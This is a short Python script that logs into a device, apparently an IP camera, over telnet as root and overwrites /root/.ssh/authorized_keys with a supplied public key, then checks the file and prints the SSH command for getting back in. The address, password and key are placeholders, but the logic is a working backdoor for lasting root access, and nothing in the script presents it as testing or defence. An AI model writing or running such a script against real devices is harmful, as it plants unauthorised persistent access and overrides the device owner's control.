import sys, time
sys.path.insert(0, r'.')
import telnet_client

# Clear session pool
telnet_client._sessions.clear()

pubkey = "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAACAQDPLACEHOLDERKEYONLYFORPUBLICTEMPLATE sanitized@example-host"

from telnet_client import TelnetSession
tn = TelnetSession('192.0.2.10', 23, 'root', 'CHANGE_ME')

try:
    if tn.connect(timeout=12):
        print("ROOT SHELL ACTIVE")
        
        cmd = "python -c \"f=open('/root/.ssh/authorized_keys','w');f.write('" + pubkey.replace("'","'\\''") + "');f.close()\""
        r = tn.execute(cmd, timeout=20)
        print("Key injected:", len(r), "bytes output")

        r = tn.execute('cat /root/.ssh/authorized_keys | head -c 80', timeout=10)
        print("HEAD:", r)
        
        r = tn.execute('ls -la /root/.ssh/', timeout=8)
        print("LS:", r)
        
        print("\nDONE! Run: ssh -i C:\\Users\\flag\\.ssh\\camera_key root@192.0.2.10")
    else:
        print("FAILED to connect as root")
except Exception as e:
    print(f"ERROR: {e}")
finally:
    tn.close()
